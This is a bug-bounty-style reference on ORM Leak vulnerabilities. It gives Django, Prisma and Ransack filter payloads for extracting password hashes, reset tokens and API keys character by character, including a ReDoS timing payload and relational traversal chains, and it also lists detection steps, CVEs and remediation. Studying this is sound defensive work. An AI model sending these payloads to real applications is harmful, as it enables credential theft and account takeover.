# ORM Leak Overview

## What is ORM Leak?

ORM Leak: apps pass user-controlled input to ORM filters without restricting queryable fields. Attackers abuse ORM operators (`__startswith`, `__contains`, `__regex`) and relational lookups to extract sensitive data (passwords, reset tokens, API keys) char-by-char. P1 when extracting credentials/auth tokens (auth bypass equivalent).

## Attack Surface

- Django apps using `filter(**request.data)` unpack
- Prisma (Node.js) passing user input to `findMany({ where: ... })`
- Rails with Ransack < 4.0.0
- Any ORM supporting field-level filtering from user input

## Key Techniques

### Django Query Filter Operators

```json
{"username": "admin", "password__startswith": "p"}
{"username": "admin", "password__contains": "secret"}
{"username": "admin", "password__regex": "^admin.*"}
```

Operators: `__startswith`, `__contains`, `__regex`, `__gt`, `__lt`

### Django Relational Filtering (One-to-One)

```json
{"created_by__user__password__contains": "p"}
```

### Django Relational Filtering (Many-to-Many)

```json
{
  "created_by__departments__employees__user__username__startswith": "a",
  "created_by__departments__employees__user__id": 1
}
```

### Django Error-Based ReDOS Leaking (MySQL)

```json
{"created_by__user__password__regex": "^(?=^pbkdf2).*.*.*.*.*.*.*.*!!!!$"}
// Timeout = prefix matched; fast response = no match
```

### Prisma (Node.js) Include/Select

```json
{"filter": {"include": {"createdBy": true}}}
{"filter": {"select": {"createdBy": {"select": {"password": true}}}}}
```

### Prisma Relational Filtering

```
filter[createdBy][resetToken][startsWith]=06
```

### Ransack (Ruby) — Pre-4.0.0

```
GET /posts?q[user_reset_password_token_start]=2f
GET /posts?q[creator_recoveries_key_start]=0
```

## Tools

| Tool | Description |
|------|-------------|
| plormber (`elttam/plormber` on GitHub) | ORM Leak time-based exploitation tool |

## Detection Methodology

1. ID endpoints accepting filter/search params
2. Test ORM operators (`__startswith`, `startsWith`, `_start`)
3. Try relational traversal through related models
4. Boolean/time-based char-by-char extraction
5. Check error messages for ORM/DB details

## Known CVEs

- CVE-2023-47117: Label Studio ORM Leak
- CVE-2023-31133: Ghost CMS ORM Leak
- CVE-2023-30843: Payload CMS ORM Leak

## Remediation

- Never pass raw user input to ORM filter methods
- Allowlist permitted filter fields
- Restrict relational lookups (no cross-model traversal)
- Upgrade Ransack to 4.0.0+ (default-restricted)
- Validate/sanitize query params server-side

## Key Takeaways

- ORM Leak: frameworks translate user input into DB queries without restricting queryable fields
- Any endpoint accepting filter/search/query params, especially DRF, Prisma, Rails+Ransack
- P1 when password hashes/reset tokens/API keys extractable; P3 if only non-sensitive fields
- Two techniques: time-based (ReDOS) and boolean-based — boolean faster, requires observable diffs
- Relational traversal amplifies impact — single endpoint exposes fields across entire data model
